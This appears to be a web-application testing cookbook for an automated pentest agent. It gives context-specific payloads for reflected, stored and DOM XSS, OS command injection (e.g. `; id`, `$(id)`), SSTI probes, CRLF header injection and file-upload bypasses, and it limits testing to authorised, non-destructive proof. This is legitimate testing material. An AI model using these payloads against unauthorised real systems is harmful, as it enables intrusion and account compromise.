# XSS and input injection — contexts, payloads and proof

## Reflected XSS
1. Mirror a unique value (e.g. zzz123) into each parameter (GET, POST, header, path) and find it in
   the response (get_flow shows the body).
2. Identify the CONTEXT of the echo: HTML body, attribute (`<div class="ECO">`), JS string
   (`var x='ECO';`), HTML comment.
3. Payload per context:
   - Body: `<svg onload=alert(1)>`, `"><img src=x onerror=alert(1)>`.
   - Attribute: `" onmouseover=alert(1) x="` or `" autofocus onfocus=alert(1) x="`.
   - JS string: `'; alert(1)//` or `</script><script>alert(1)</script>`.
   - Comment: `--><script>alert(1)</script><!--`.
4. Light filter bypass: case (`<ScRiPt>`), encoding (`%3Csvg`), no closing (`<svg onload=alert(1)//
`), alternative tags (details, video, body onload), varied event handlers.

## Stored XSS
1. Inject the payload into a persisted field (name, comment, bio, file name).
2. Proof = the response of ANOTHER request that renders the data (or the same page re-fetched). The
   INSERTION response is not proof — the READ is.
3. Check whether the data reaches another user (admin panel, email, notification) — bigger impact.

## DOM-based XSS
1. browser_evaluate: `document.documentElement.outerHTML.includes('zzz123')` does not work for the
   DOM; instead look for sinks: `for (k in window) if (window[k] && window[k].toString().includes('innerHTML'))`.
   Better: grep the .js files for `innerHTML`, `outerHTML`, `document.write`, `eval(`, `setTimeout(` with a
   string.
2. Trace the source: location.hash, location.search, postMessage, referrer, localStorage.
3. Test in the browser: navigate with `#<svg onload=alert(1)>` and see whether it executes (the alert
   is visible via CDP only if it is a dialog; prefer `console.log`/a DOM effect observable in the
   snapshot).

## Command injection (OS)
- Fields that become an argument (ping host, file name to convert, export command).
- Windows: `& whoami`, `| whoami`, `%0a whoami`; Unix: `; id`, `| id`, `` `id` ``, `$(id)`, `%0a id`.
- Proof without destroying: output echo, timing (sleep 5), stderr in an error response.
- Never rm/mkfs/reboot — read-only commands only.

## SSTI (Server-Side Template Injection)
- Probe per engine: `{{7*7}}` Jinja2/Twig, `${7*7}` FreeMarker/Spring EL, `<%= 7*7 %>` ERB/EJS,
  `#{7*7}` Ruby, `{{7*'7'}}` distinguishes Jinja (7777777) from Twig (49).
- 49/7777777 echoed back = server-side execution = critical flag_flow. Explore with rag_search (cookbook
  per engine), stopping at the first piece of internal data (e.g. user list) — no destructive RCE.

## CRLF / Header injection
- Payload `%0d%0aSet-Cookie:%20x=1` in parameters that become a header (redirect, download filename).
- Response with an extra header = proof.

## File upload (with authorization)
- Double extension (shell.php.png), null byte (%00 — legacy), forged content-type, SVG with script.
- Proof: GET of the file + execution/echo. Always remove the artifact at the end (OPSEC).
